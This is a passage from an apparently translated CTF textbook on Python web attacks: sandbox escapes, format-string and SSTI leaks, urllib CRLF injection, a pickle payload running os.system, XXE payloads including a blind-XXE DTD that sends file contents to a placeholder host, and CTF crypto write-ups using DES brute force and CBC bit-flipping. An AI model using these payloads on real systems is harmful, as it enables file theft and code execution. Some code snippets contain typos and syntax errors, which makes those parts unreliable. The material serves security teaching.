在 Python 中，一切皆对象，因此我们可以使用 Python 的内置方法来查找对象的父类和子类，例如 `[].__class__` 是 `<class 'list'>`，`[].__class__.__mro__` 是 `(<class 'list'>, <class 'object'>)`，而 `[].__class__.__mro__[-1].__subclasses__()` 将找到 `object` 的所有子类。



例如，项目 40 是一个文件对象（实际索引可能不同，需要动态识别），可用于读写文件。

```python
>>> [].__class__.__mro__[-1].__subclasses__()[40]
<type 'file'>
>>> [].__class__.__mro__[-1].__subclasses__()40.read()
'## \n# User Database\n# \n ......'
```

无需导入即可使用的函数，如`open`和`eval`，属于全局模块`__builtins__`。因此你可以尝试`__builtins__.open()`等。如果函数被删除，也可以使用`reload()`来恢复它。

```python
>>> del __builtins__.open
>>> __builtins__.open
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
AttributeError: 'module' object has no attribute 'open'
>>> __builtins__.open
KeyboardInterrupt
>>> reload(__builtins__)
<module '__builtin__' (built-in)>
>>> __builtins__.open
<built-in function open>
```

#### 3.2.1.4 Eval 的代码执行

`eval`在任何语言中都是危险的，我们可以在 Python 中通过`exec()`（Python 2）、`execfile()`、`eval()`、`compile()`、`input()`（Python 2）等动态执行一段 Python 代码来尝试它。

```python
>>> input()
open("/etc/passwd").read()
'## \n# User Database\n# \n ......'
>>> eval('open("/etc/passwd").read()')
'## \n# User Database\n# \n# ......'
```

### 3.2.2 格式化字符串

CTF Python 挑战涉及模板引擎（如 Jinja2）的注入。这些漏洞通常是在服务器端渲染相关页面时，由于未过滤用户输入而直接引入的。通过向模板引擎注入一些特定的指令格式，例如`{{1+1}}`的响应是 2，我们可以判断相关网页存在漏洞。此类特性不仅限于 Web 应用程序，也存在于 Python 原生字符串中。

#### 3.2.2.1 原生 % 字符串

以下代码实现了登录功能。由于用户输入未经过滤，并直接用作调用`print`函数的参数的一部分，导致用户密码泄露。

```python
userdata = {"user" : "jdoe", "password" : "secret" }
passwd = raw_input("Password: ")
if passwd != userdata["password"]:
    print ("Password " + passwd + " is wrong for user %(user)s") % userdata
```

例如，用户可以通过输入`%(password)s`来获取用户的真实密码。

#### 3.2.2.2 Format 方法相关

上述示例也可以使用`format`方法重写（仅关键部分）：

```python
print ("Password " + passwd + " is wrong for user {user}").format(**userdata)
```

如果`passwd = "{password}"`，则可以获取 3.2.2.1 中描述的实际密码。此外，`format`方法还有其他用途。例如，以下代码：

```python
>>> import os
>>> '{0.system}'.format(os)
'<built-in function system>'
```

它将`0`替换为格式中的一个参数，然后继续获取相关属性。这使我们能够从代码中获取敏感信息。

以下引用来自[`​lucumr.​pocoo.​org/​2016/​12/​29/​careful-with-str-format/​`](http://lucumr.pocoo.org/2016/12/29/careful-with-str-format/)

```python
CONFIG = {'SECRET_KEY': 'super secret key'}

class Event(object):
    def __init__(self, id, level, message):
        self.id = id
        self.level = level
        self.message = message

def format_event(format_string, event):
    return format_string.format(event=event)
```

如果`format_string`是`{event.__init__.__globals__[CONFIG][SECRET_KEY]}`，则可以泄露敏感信息。

理论上，我们可以参考上述方法，通过类的各种继承关系来查找所需信息。

#### 3.2.2.3 Python 3.6 中的 f-string

f-string 是 Python 3.6 中的一个新特性，它赋予字符串通过`f`标签检索当前上下文中变量的能力。例如：

```python
>>> a = "Hello"
>>> b = f"{a} World"
>>> b
'Hello World'
```

它不仅限于属性，现在还可以执行代码。

```python
>>> import os
>>> f"{os.system('ls')}"
bin etc lib media proc run srv tmp var
dev home linuxrc mnt root sbin sys usr
'0'
>>> f"{(lambda x: x - 10)(100)}"
'90'
```

然而，目前没有办法将普通字符串转换为 f-string，这意味着用户可能无法控制 f-string，也无法利用它。

### 3.2.3 Python 模板注入

许多 Python Web 应用程序涉及模板的使用，例如 Tornado、Flask 和 Django。有时服务器需要向客户端发送动态数据。模板引擎不是使用字符串拼接，而是动态解析模板，替换传入模板引擎的变量，最后呈现给用户。

SSTI 服务器模板注入是由通过不安全的字符串拼接构建模板文件并对用户输入过于信任的代码引起的。大多数模板引擎本身没有问题，因此我们审计的重点是找到通过字符串拼接构建的模板，并且用户输入可以影响字符串拼接过程。

以 Flask 为例（类似于 Tornado 的模板语法，重点仅在于查找关键漏洞）。在处理疑似存在模板注入漏洞的站点时，首先查看`render_*`等函数，看其参数是否受用户控制。如果模板文件名可控，例如：

```python
render_template(request.args.get('template_name'), data)
```

配合上传漏洞，构造模板，完成模板注入。

对于以下示例，我们应重点关注`render_template_string(template)`函数，其参数`template`是通过格式化字符串构建的，其中`request.url`未经过滤，可由用户直接控制。

```python
from flask import Flask
from flask import render_template
from flask import request
from flask import render_template_string

app = Flask(__name__)

@app.router('/test',methods=['GET', 'POST'])
def test():
    template = '''
    <div class="center-content error">
        <h1>Oops! That page doesn't exist.</h1>
        <h3>%s</h3>
    </div>
    ''' %(request.url)
    return render_template_string(template)

if __name__ == '__main__':
    app.debug = True
    app.run()
```

然后直接将恶意代码传入 URL，例如`{{self}}`，它将被拼接到模板中。由于模板在渲染时会自动在服务器的渲染上下文中查找相关内容，将其填充到模板中会导致敏感信息泄露，甚至存在执行任意代码的漏洞。

利用此漏洞最简单的方法是使用`{{variable}}`导出上下文变量，但更好的方法是找到可以直接使用的库或函数，或者通过继承找到一个对象来执行任意代码，如上所述。

### 3.2.4 URllib 和 SSRF

Python 的 URllib 库（Python 2 中为`urllib2`，Python 3 中为`urllib`）存在一些 HTTP 协议流注入漏洞。如果攻击者能够控制 Python 代码访问任意 URL，或允许 Python 代码访问恶意 Web 服务器，此漏洞可能危及内网服务安全。

对于此类漏洞，我们主要关注服务器使用的 Python 版本是否存在相应漏洞，以及攻击目标是否会受到 SSRF 攻击的影响。例如，一个从图片下载的 Python 服务被用于攻击内网部署的未加密 Redis 服务器。

#### 3.2.4.1 CVE-2016-5699

CVE-2016-5699：在 Python 2.7.10 之前版本和 Python 3.x 3.4.4 之前版本的`urllib2`和`urllib`的`HTTPConnection.putheader`函数中存在 CRLF 注入漏洞。远程攻击者可以利用此漏洞，在 URL 中使用 CRLF 序列注入任意 HTTP 头。



`urlencode`的值可以在 HTTP 解析`host`时被接收，随后`host`的值会被解码并包含在 HTTP 数据流中。在此过程中，由于没有进一步的验证或编码，可以注入换行符。

例如，在存在漏洞的 Python 版本中运行以下代码：
```python
import sys
import urllib
import urllib.error
import urllib.request

url = sys.argv[1]
try:
    info = urllib.request.urlopen(url).info()
    print(info)
except urllib.error.URLError as e:
    print(e)
```
其功能是从命令行参数接收一个 URL，然后访问它。为了查看`urllib`请求期间发送的 HTTP 头，我们使用`nc`命令监听端口，以查看该端口接收到的数据。
```
nc -l -p 12345
```
向`127.0.0.1:12345`发送一个正常请求，可以看到 HTTP 头为：
```
GET /foo HTTP/1.1
Accept-Encoding: identity
User-Agent: Python-urllib/3.4
Connection: close
Host: 127.0.0.1:12345
```
然后我们使用一个构造的恶意地址。`/poc.py http://127.0.0.1%0d%0aX-injected:%20header%0d%0ax-leftover:%20:12345/foo`
可以看到 HTTP 头变为：
```
GET /foo HTTP/1.1
Accept-Encoding: identity
User-Agent: Python-urllib/3.4
Host: 127.0.0.1
X-injected: header
x-leftover: :12345
Connection: close
```
与正常请求模式相比，新增了`x-injected: header`行，因此我们可以以类似于 SSRF 攻击的方式攻击 Redis 或内网上的其他应用程序。

除了针对 IP 地址外，该漏洞在使用域名时也有效，但需要为 DNS 查询插入一个空字节。例如，URL：`http://localhost%0d%0ax-bar:%20:12345/foo`将解析失败，但 URL：`http://localhost%00%0d%0ax-bar:%20:12345/foo`将正常解析并将请求发送到`127.0.0.1`。

请注意，HTTP 重定向也可以利用此漏洞，如果攻击者提供的 URL 是一个恶意 Web 服务器，该服务器可以重定向到另一个 URL，这同样可能导致协议注入。

#### 3.2.4.2 CVE-2019-9740

CVE-2019-9740：Python `urllib` 也存在 CRLF 注入漏洞，攻击者可以通过控制 URL 参数执行 CRLF 注入攻击。例如，我们可以通过修改 CVE-2016-5699 的 poc 来复现上述 CVE-2016-5699。
```python
import sys
import urllib
import urllib.error
import urllib.request

host = "127.0.0.1:1234?a=1 HTTP/1.1\r\nCRLF-injection: test\r\nTEST: 123"
url = "http://"+ host + ":8080/test/?test=a"
try:
    info = urllib.request.urlopen(url).info()
    print(info)
except urllib.error.URLError as e:
    print(e)
```
如你所见，HTTP 头如下所示：
```
GET /?a=1 HTTP/1.1
CRLF-injection: test
TEST: 123:8080/test/?test=a HTTP/1.1
Accept-Encoding: identity
Host: 127.0.0.1:1234
User-Agent: Python-urllib/3.7
Connection: close
```

### 3.2.5 Python 中的反序列化

每种语言都实现了反序列化，Python 也不例外。在反序列化过程中，由于反序列化库的实现不同，当用户输入过于可信时，用户输入数据被直接送入反序列化库，可能导致任意代码执行问题。可能存在问题的 Python 库包括`pickle`、`cPickle`和`PyYAML`，应重点关注以下方法：`Loads()`、`pickle.load()`、`cpickle.load()`、`cpickle.load()`、`yaml.load()`。以下重点介绍`pickle`的使用，其他反序列化方法类似。

`pickle`中存在`__reduce__`魔术方法，用于确定类如何被反序列化。如果`__reduce__`方法返回一个包含 2 到 5 个实体的元组，该元组的内容将用于序列化此类的对象。前两项是必需的。元组内容的第一项是一个可调用对象，第二项是调用该可调用对象时的参数。例如，以下 exp 生成的 payload 在反序列化时执行`os.system("id")`。当用户控制需要反序列化的字符串时，传入 payload 可能导致一些问题。例如，如果以下反序列化的结果直接传递给`pickle.loads()`，则会执行`os.system("id")`。
```python
import pickle
import os

class test(object):
    def __reduce__(self):
        return os.system, ("id",)

payload = pickle.dumps(test())
print(payload)

##### python3: 默认协议版本为 3，与 python 2 不兼容。
# b'\x80\x03cnt\nsystem\nq\x00X\x02\x00\x00\x00idq\x01\x85q\x02Rq\x03.'

##### python2: 默认协议版本为 0，python 3 也可用。
##### cposix
##### system
##### p0
##### (S'id'
##### p1
##### tp2
##### Rp3
##### .
```

`pickle`中有很多操作码，通过这些操作码，我们可以构建调用栈并实现许多其他功能。例如，Code-Breaking 2018 涉及一个反序列化主题。在反序列化阶段，可用于反序列化的库有限，`__reduce__`只能实现一个函数的调用。因此，需要手动编写反序列化内容，以达到绕过过滤和任意代码执行的目的。

### 3.2.6 Python XXE

无论使用何种语言，在处理 XML 时总是存在 XXE 漏洞的可能性，因此在审计代码是否存在 XXE 漏洞时，主要关注 XML 的处理以及是否禁用了对外部实体的处理。例如，对于一个 Web 应用程序，请求头中的`Content-type`决定了用户输入的类型，对 JSON 调用 JSON 处理器，对 XML 调用 XML 处理器，而在此过程中恰好没有对外部实体进行过滤，当用户输入 XML 时就会导致 XXE 问题。

XXE 是 XML 外部实体注入。外部实体类似于 Word 中“宏”的作用，用户可以预定义一个实体，然后在文档中多次调用它，或在多个文档中调用同一个实体。XML 定义了两种类型的实体注入实体：普通实体，用于 XML 文档；参数实体，用于 DTD 文件。

Python 中最常见的处理 XML 的方式是`xml`库，我们需要关注`parse`方法，查看输入的 XML 是否直接处理用户输入，以及是否禁用了对外部实体的解析。然而，自 Python 3.7.1 版本起，默认禁用 XML 外部实体的解析，因此也需要注意代码运行的 Python 版本。关于具体的 xml 库安全问题，读者可以查阅`xml`库的官方文档：[`docs.python.org/3/library.xml.html/`](https://docs.python.org/3/library.xml.html/)。



以下代码包含两种常见的 XXE 攻击载荷，一种用于读取文件，另一种用于探测内网，然后通过 Python 解析其中的 XML。代码本身未对外部实体进行限制，从而导致了 XXE 漏洞。

```python
##### coding=utf-8
import xml.sax

x = """<?xml version="1.0" encoding="utf-8"? >
<!DOCTYPE xdsec [
<!ELEMENT methodname ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd" >
]>
<methodcall>
<methodname>&xxe;</methodname>
</methodcall>"""

x1 = """<?xml version="1.0" encoding="utf-8"? >
<!DOCTYPE xdsec [
<!ELEMENT methodname ANY >
<!ENTITY xxe SYSTEM "http://127.0.0.1:8005/xml.test" >
]>
<methodcall>
<methodname>&xxe;</methodname>
</methodcall>"""

class MyContentHandler(xml.sax.ContentHandler):
    def __init__(self):
        xml.sax.ContentHandler.__init__(self)

    def startElement(self, name, attrs):
        self.chars = ""

    def endElement(self, name):
        print name, self.chars

    def characters(self, content):
        self.chars += content

parser = MyContentHandler()
print xml.sax.parseString(x, parser)
print xml.sax.parseString(x1, parser)
```

运行此代码将打印出 `/etc/passwd` 的内容，并且会收到一个针对 `127.0.0.1:8005` 的 HTTP 请求。

```
$ nc -l 8005
GET /xml.test HTTP/1.0
Host: 127.0.0.1:8005
User-Agent: Python-urllib/1.17
Accept: */*
```

除了这种情况，有时源程序在解析 XML 数据后并不导出数据，因此无法从返回结果中获取所需内容。在这种情况下，我们可以使用盲注 XXE 作为攻击方法，同样利用 XML 实体的各种操作，攻击载荷如下所示。

```xml
<!DOCTYPE updateProfile[
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % dtd SYSTEM "http://xxx/evil.dtd">
%dtd;
%send;
]>
```

使用 `file://` 或 `php://filter` 获取目标文件的内容，并将内容作为 HTTP 请求发送到服务器。由于参数实体不能在实体定义中被引用，我们需要将嵌套的实体声明放在外部 DTD 文件中，例如下面所示的 `eval.dtd`。

`eval.dtd`:

```xml
<!ENTITY % all
"<!ENTITY &#x25 send SYSTEM 'http://xxx.xxx.xxx.xxx/?data=%file; '>"
>
%all;
```

可以通过在服务器上建立一个监听器来获取数据。在某些情况下，待提取的数据中可能存在特殊字符。此时，可以使用 CDATA 来包裹待提取的数据。互联网上有大量相关信息，因此此处不再赘述。

### 3.2.7 `sys.audit`

2018 年 6 月，Python 的 PEP-0578 增加了一个审计框架，为测试框架、日志框架和安全工具提供了监控和限制 Python 运行时行为的能力。

Python 提供了对许多常见操作系统底层函数的访问。虽然这对“一次编写，到处运行”的脚本很有用，但它使得监控用 Python 编写的软件变得困难。由于 Python 的原生系统 API，现有的监控审计工具要么在上下文信息方面受限，要么干脆被绕过。

上下文约束意味着系统监控可以报告某个操作已发生，但无法解释导致该操作的事件序列。例如，系统级网络监控可以报告“端口 5678 上开始监听”，但可能无法提供程序中的进程 ID、命令行参数、父进程等信息。

审计绕过是一种可以通过多种方式实现的功能，其中一些会被监控，而另一些则会被绕过。例如，审计系统会专门监控对 `curl` 的调用以发出 HTTP 请求，但 Python 的 `URlRetrieve` 函数则不会被监控。

此外，Python 的一个独特之处在于，通过操纵导入系统的搜索路径或在路径上放置文件而非预期文件，很容易影响应用程序中运行的代码。当开发者创建与他们打算使用的模块同名的脚本时，经常会出现这种情况。例如，一个 `random.py` 文件试图导入标准库 `random`，但实际上执行的是用户的 `random.py`。

### 3.2.8 CTF Python 案例

#### 3.2.8.1 Royal Online Casino (SWPU 2018)

题目是一个 Flask Web 应用。以下是从任意文件读取并检索 `views.py` 的代码：

```python
def register_views(app):
    @app.before_request
    def reset_account():
        if request.path == '/signup' or request.path == '/login':
            return
        uname = username = session.get('username')
        u = User.query.filter_by(username=uname).first()
        if u:
            g.u = u
            g.flag = 'swpuctf{xxxxxxxxxxxxxx}'
        if uname == 'admin':
            return
        now = int(time.time())
        if (now - u.ts >= 600):
            u.balance = 10000
            u.count = 0
            u.ts = now
            u.save()
            session['balance'] = 10000
            session['count'] = 0

    @app.route('/getflag', methods=('POST',))
    @login_required
    def getflag():
        u = getattr(g, 'u')
        if not u or u.balance < 1000000:
            return '{"s": -1, "msg": "error"}'
        field = request.form.get('field', 'username')
        mhash = hashlib.sha256(('swpu++{0.' + field + '}').encode('utf-8')).hexdigest()
        jdata = '{{"{0}":' + '"{1.' + field + '}", "hash": "{2}"}}'
        return jdata.format(field, g.u, mhash)
```

`__init__.py` 如下所示。

```python
from flask import Flask
from flask_sqlalchemy import SQLAlchemy
from .views import register_views
from .models import db

def create_app():
    app = Flask(__name__, static_folder='')
    app.secret_key = '9f516783b42730b7888008dd5c15fe66'
    app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:////tmp/test.db'
    register_views(app)
    db.init_app(app)
    return app
```

然后使用得到的 `secret_key`，我们可以伪造 session，生成一个满足 `getflag` 条件的 session。

`Getflag` 的格式可以直接注入一些数据，但需要从 `g.u` 中弹出。题目给出了一个提示：为了方便，给用户提供了一个 `save` 方法，因此使用 `__globals__` 弹出以获取 flag，载荷见图 3.32。

![获取 flag](img/506531_1_En_3_Fig32_HTML.png)

图 3.32

获取 flag

#### 3.2.8.2 mmmmy (NetDing Cup 2018 Online Tournament)

登录伪造的 JWT 后，发现是一个消息功能，并且输入被原样打印在页面上，这应该是一个 SSTI。经过测试，我们发现许多关键字被过滤了，例如“'”、“”、“OS”、“_”、“{{”等。每当出现这些关键字时，就直接打印 None。虽然过滤了“{{”，但可以使用“{%”，例如“{% if 1%} 1 {% endif %}”会打印“1”。

我们需要思考如何绕过。首先，当“__”被过滤时，可以使用“[]”结合请求中的参数来绕过，例如使用“{% if ()[request.args.a]%}”，在 URL 中设置“/bbs?a=_ _class_ _”。现在构造一个读取任意文件的载荷如下

GET `a=__class__&b=__base__&c=__subclasses___&d=pop&e=/flag`

POST
```
{%if ()[request.args.a][request.args.b][request.args.c]()request.args.d(request.args.e).read()[0:1]==chr(102) %}~mmm~{%endif%}
```

但出现了 500 错误，因此考虑没有 `chr` 函数。然后，像往常一样，获取 `chr` 函数。

GET `a=__class__&b=__base__&c=__subclasses__&d=pop&e=/flag&a1=__init__&a2=__globals__&a3=__builtins__`

POST
```
{%set chr=()[request.args.a][request.args.b][request.args.c]()[59][request.args.a1][request.args.a2][request.args.a3].chr %}
```

然后可以使用脚本进行盲注，如图 3.33 所示。

![获取 flag](img/506531_1_En_3_Fig33_HTML.png)

图 3.33

获取 flag

除了盲注，还有另一种直接打印明文的方法，使用 jinja2 中的 `print`，见图 3.34。结果见图 3.35。

![使用 print](img/506531_1_En_3_Fig34_HTML.png)

图 3.34

使用 print

![结果](img/506531_1_En_3_Fig35_HTML.png)

图 3.35

结果

## 3.3 密码学与逆向知识




密码学算法和伪随机数算法在开发中以及 CTF 竞赛中经常被使用。除了在 CRYPTO 类别下对密码学算法的纯粹考量，Web 挑战也涉及密码学的应用，最常见于密码或用户凭证等敏感信息的加密存储，以及重要信息的验证。这些过程可能隐藏着一些密码学的误用，而竞赛中，在成功伪造出我们需要的信息后，可以结合其他漏洞利用来获取 flag。

除了密码学，混淆和加密源代码也是常规操作。利用 Python、PHP、JavaScript 等语言的特性，竞赛题目使代码变得不那么直观，更难以分析，但一旦掌握了方法，参赛者就能快速分析出隐藏在混淆背后的秘密。

本节讨论 CTF 中常见的 Web+CRYPTO 或 Web 逆向挑战。

### 3.3.1 密码学知识

结合密码学和 Web 的挑战通常包含明显的提示，例如题目关键词中的`ENCRYPT`、`DECRYPT`等，甚至直接将相关代码提供给参赛者分析。

#### 3.3.1.1 分组加密

分组加密是将一个非常长的字符串分割成若干个固定长度（分组长度）的字符串，使用与分组长度相等的密钥对每一块明文进行加密，然后将加密结果拼接起来得到加密结果的过程。当然，在分组过程中，分组的长度可能不是分组长度的整数倍，因此我们需要对分组进行填充，使得明文的长度是分组长度的整数倍。填充过程恰好可以帮助我们识别分组加密。

#### 3.3.1.2 加密方法的识别

在分组加密中，明文在加密过程中被分成等长的块。随着明文长度的增加，密文的长度可能保持不变，也可能每次增加一个固定长度，而这个增加的长度就是分组加密中使用的密钥长度。本主题中使用的两种常见加密算法是`AES`和`DES`。其中，`DES`的固定分组长度为 64 位，而`AES`有`AES-128`、`AES-192`和`AES-256`。由此可以确定使用的是哪种加密算法，然后根据题目提供的信息，暴力破解密钥，或使用其他攻击方法伪造密文。

分组加密有六种模式：`ECB`、`CBC`、`CFB`、`PCBC`、`OFB`和`CTR`。每种模式加密的区别可以参考密码学部分。

#### 3.3.1.3 ECB 模式

`ECB`（电子密码本）模式的工作流程图如图 3.36 和 3.37 所示。

![](img/506531_1_En_3_Fig36_HTML.png)

图 3.36

`ECB`（电子密码本）模式的工作流程图

![](img/506531_1_En_3_Fig37_HTML.png)

图 3.37

`ECB`（电子密码本）模式的工作流程图

在加密过程中，待加密的消息根据分组大小被分成若干块，然后使用密钥分别加密几块明文，并将加密结果拼接在一起得到密文。解密过程类似。这种加密方式最大的问题是，所有块都使用相同的密钥进行加密，如果明文相同，那么产生的密文也相同。因此，在这种`ECB`加密方式中，我们只需要关注某一组已知且可控的明文及其对应的加密结果，就可以攻击其余的加密块。

这里有一个 HITCON 2018 Oh My Reddit 的例子。题目代码可以在[`​github.​com/​orangetw/​My-CTF-Web-Challenges/​tree/​master/​hitcon-ctf-2018/​oh-my-raddit/​src`](https://github.com/orangetw/My-CTF-Web-Challenges/tree/master/hitcon-ctf-2018/oh-my-raddit/src)找到。

根据提示，flag 是`hitcon{ENCRYPTION_KEY}`，我们知道这是密码和 Web 的结合；查看提示界面，上面写着：`assert ENCRYPTION_KEY.islower()`

密钥全是小写字符。

查看题目中的链接和对应的明文，很容易看出，随着标题长度的变化，密文每次长度变化时都会改变 16 个字符，由此可以推断密钥长度为 64 位，加密方法很可能是`DES`。

我们在网页中发现了两个有趣的链接，它们的标题都以字符串“Bypassing W”开头，并且密文中都有相同的“1d8feb029243ed633882b1034e878984”。<a href="?s=4b596c43212b27b7c948390491293dd24f6f5f3b635ddb984c1c23f162d392ccf900061d8b6338771d8feb029243ed633882b1034e8789849136472bd93ffe2dfd8017786de53c1785a67bbbcecad1c78b096aa66c3ff957aaa3bb913d35c75f">Bypassing Web Cache Poisoning Countermeasures</a><a href="?s=b0b7a350f4a4f27848b204d056b25fb0f785e6357390b3bc73bbbbffc6bf5071b47143690fe718f21d8feb029243ed633882b1034e878984233b2d964a4138bbfe4bcb8834342001d2446e0f6d464355833f3b6c39beee1bfd5d3bce98966870">Bypassing WAFs and cracking XOR with Hackvertor</a>可以假设用于加密的模式是`ECB`模式（因为如果开头和结尾都不同，相同的字符串加密结果相同）。然后，根据我们现在所知。

*   密钥长度为 64 位，8 个字符，可能是`DES`加密。

*   密钥中的所有字符都是小写字符。

*   “Bypassing W”中 8 个字符之一的加密结果可能是“3882b1034e878984”。

我们可以尝试暴力破解密钥。由于 388... .984 字符串出现在后面，我们也应该使用 8 位窗口来暴力破解“Bypassing W”作为明文，即按照“assing+W”、“passing+”（使用“+”是因为标题可能被 URL 编码）的顺序尝试。

我们使用`hashcat`工具。

```
> hashcat64.exe -m 14000 3882b1034e878984:617373696e672b57 -a 3 ?l?l?l?l?l?l?l -force
hashcat (v4.2.1) starting......

Minimum password length supported by kernel: 8
Maximum password length supported by kernel: 8
...
3882b1034e878984:617373696e672b57:lldgonaro
```

命令“617373696e672b57”是将“assing+W”转换为十六进制代码的结果。运行结束时，我们得到一个可能的密钥“lldgonaro”。使用此密钥解密密文。

```python
from Crypto.Cipher import DES
import binascii

key = 'lldgonaro'
cipher = DES.new(key, DES.MODE_ECB)
ciphertext = binascii.unhexlify(b"2e7e305f2da018a2cf8208fa1fefc238522c932a276554e5f8085ba33f9600b301c3c95652a912b0342653ddcdc4703e5975bd2ff6cc8a133ca92540eb2d0a42)")
print(cipher.decrypt(ciphertext))
# b'm=d&f=uploads%2F70c97cc1-079f-4d01-8798-f36925ec1fd7.pdf \x08\x08\x08\x08\x08\x08\x08\x08\x08'

plaintext = b'm=d&f=app.py'
padding = abs(8-(len(plaintext)%8)))
plaintext = plaintext + bytes([padding]) * padding
print(plaintext)
# b'm=d&f=app.py \x04\x04\x04\x04'

print(binascii.hexlify(cipher.encrypt(plaintext)))
##### b'e2272b36277c708bc21066647bc214b8'
```

如果解密成功且内容有意义，可以假设密钥是正确的。然而，我们按照格式提交 flag 后，得到了一个错误。

再次查看题目，有一个与文件下载相关的链接，通过分析这个链接，我们可以发现一个任意文件下载漏洞。

下载`app.py`进行分析，最终得到密钥。

```
$ curl http://localhost:8080/?s=e2272b36277c708bc21066647bc214b8
##### coding: UTF-8
import os
import web
import urllib
import urlparse
from Crypto.Cipher import DES

web.config.debug = False
ENCRPYTION_KEY = 'megnnaro'
```

#### 3.3.1.4 CBC 模式




在 CBC（密码块链接）模式中，每个明文块都需要与前一个块不同，然后进行加密，最后将加密后的块拼接起来以获得最终字符串。这使得每个明文块的加密都依赖于所有前面的明文块，并通过 CBC 加密过程中的 IV（初始化向量）确保每条消息的唯一性。其工作流程如图 3.38 和 3.39 所示。

![](img/506531_1_En_3_Fig38_HTML.png)

图 3.38

CBC（密码块链接）模型的工作流程图（来自维基百科）

![](img/506531_1_En_3_Fig39_HTML.png)

图 3.39

CBC（密码块链接）模型的工作流程图（来自维基百科）

异或运算具有以下特性。
`a xor b xor a = b`
`a xor 0 = a`

IV 和分组直接参与异构解密过程，导致对质疑过程的两种常见攻击：通过 IV 影响第一个明文分组，以及通过*第 n 个*密钥分组影响第 n+1 个明文分组。

根据解密过程，如果我们修改*第 n 个*分组的解密结果，令`p_n`表示*第 n 个*明文，`c_n`表示*第 n 个*密文，`dec(key, c)`表示解密算法，`key`表示密钥。代码如下。
`p_n = dec(key, c_n) xor c_n-1`
`p_n_modify = dec(key, c_n) xor c_n-1_modify`
`c_n-1_modify = p_n_modify xor p_n xor c_n-1`

如果你想修改某个分组的解密结果，你只需要知道原始明文是什么，你想修改什么，以及从前一个分组传递回来的是什么（对于第一个分组则是 IV）。

以下是 PicoCTF 2018 年 Secure Logon 主题的一个示例，它提供了服务器端代码：[`​github.​com/​shiltemann/​CTF-writeups-public/​blob/​master/​PicoCTF_​2018/​writeupfiles/​server_​noflag.​py`](https://github.com/shiltemann/CTF-writeups-public/blob/master/PicoCTF_2018/writeupfiles/server_noflag.py)。在`/flag`路由下，只有当从 cookie 中获取的 AES 加密 JSON 字符串中的`admin`字段为 1 时，才会将 flag 显示到页面上。

```python
@app.route('/flag', methods=['GET'])
def flag():
    try:
        encrypted = request.cookies['cookie']
    except KeyError:
        flash("Error: Please log-in again.")
        return redirect(url_for('main'))
    data = AESCipher(app.secret_key).decrypt(encrypted)
    data = json.loads(data)
    try:
        check = data['admin']
    except KeyError:
        check = 0
    if check == 1:
        return_template('flag.html', value=flag_value)
    flash("Success: You logged in! Not sure you'll be able to see the flag though.", "success")
    return_template('not-flag.html', cookie=data)
```

Cookie 生成算法在`/login`路由中给出。

```python
@app.router('/login', methods=['GET', 'POST'])
def login():
    if request.form['user'] == 'admin':
        message = "I'm sorry the admin password is super secure. You're not getting in that way."
        category = 'danger'
        flash(message, category)
        return_template('index.html')
    resp = make_response(redirect("/flag"))
    cookie = {}
    cookie['password'] = request.form['password']
    cookie['username'] = request.form['user']
    cookie['admin'] = 0
    print(cookie)
    cookie_data = json.dumps(cookie, sort_keys=True)
    encrypted = AESCipher(app.secret_key).encrypt(cookie_data)
    print(encrypted)
    resp.set_cookie('cookie', encrypted)
    return resp
```

使用的加密算法如下。

```python
class AESCipher:
    """Usage:
    c = AESCipher('password').encrypt('message')
    m = AESCipher('password').decrypt(c)
    Tested under Python 3 and PyCrypto 2.6.1.
    """
    def __init__(self, key):
        self.key = md5(key.encode('utf8')).hexdigest()
    def encrypt(self, raw):
        raw = pad(raw)
        iv = Random.new().read(AES.block_size)
        cipher = AES.new(self.key, AES.MODE_CBC, iv)
        return b64encode(iv + cipher.encrypt(raw))
    def decrypt(self, enc):
        enc = b64decode(enc)
        iv = enc[:16]
        cipher = AES.new(self.key, AES.MODE_CBC, iv)
        return unpad(cipher.decrypt(enc[16:])).decode('utf8')
```

...

通过分析`login`函数和`AESCipher`，我们知道：使用了 AES-128-CBC 加密算法；cookie 的内容是`base64(iv, data)`；`data`是`json.dumps(cookie)`的结果；cookie 包含`{"admin": 0, "username": "something", "password": "something"}`，并且按键字母顺序排序。

为了使`admin`变为 1，我们需要执行 CBC 位翻转攻击。

根据`json.dumps`的结果，要修改的字符位于整个加密字符串的第 11 位，将其从 0 改为 1。

```python
import json
data = {"admin": 0, "username": "something", "password": "something"}
print(json.dumps(data, sort_keys=True))
##### {"admin": 0, "password": "something", "username": "something"}
```

根据 16 字节的分组长度，我们可以判断要翻转的字符位于第一组的第 11 个位置。

根据公式，我们开始翻转攻击。所需的 IV 已经存储在 cookie 的 base64 解码结果的前 16 位中。然后，我们所需的所有信息都已满足，开始编写翻转程序。

```python
from Crypto.Cipher import AES
import binascii
import base64
import json
ciphertext = "0pocvdCvNFj0MwCKqxkMvF2a8PuOsrFeGDeVo0qt5/tAnSgXYhKpNr087gehJLuM92u8PpaXXiMPf1YQQ9o06m+EjuIfk8wYgqUF3GoTnHQ="
ciphertext = base64.b64decode(ciphertext)
ciphertext = list(ciphertext)
ciphertext[10] = ciphertext[10] ^ ord('0') ^ ord('1')
print(base64.b64encode(bytes(ciphertext)))
##### b'0pocvdCvNFj0MwGKqxkMvF2a8PuOsrFeGDeVo0qt5/tAnSgXYhKpNr087gehJLuM92u8PpaXXiMPf1YQQ9o06m+EjuIfk8wYgqUF3GoTnHQ='
```

用翻转后的新 cookie 替换旧 cookie，即可成功获取 flag。

### 3.3.1.5 Padding Oracle 攻击

Padding Oracle 是一种针对基于服务器解密信息表示的应用程序的填充攻击，针对 CBC 加密模型，其关键在于填充的使用。在分组加密中，所有明文字符串都需要被划分为固定长度的分组，以满足填充的需要，填充将明文补充为一个完整的数据块。

填充有多种规则，最常见的是 PKCS#5 标准中定义的规则，即当明文中的最后一个数据块包含*N*个内容为*N*的填充数据时（*N*取决于明文块最后一部分数据的长度）。每个字符串应至少包含一个填充块，即当需要一个额外块时，添加 01；当需要两个额外块时，添加 02。当字符串长度恰好是分组长度的整数倍时，会添加一个额外的填充块，见图 3.40。

![](img/506531_1_En_3_Fig40_HTML.png)

图 3.40

填充结果

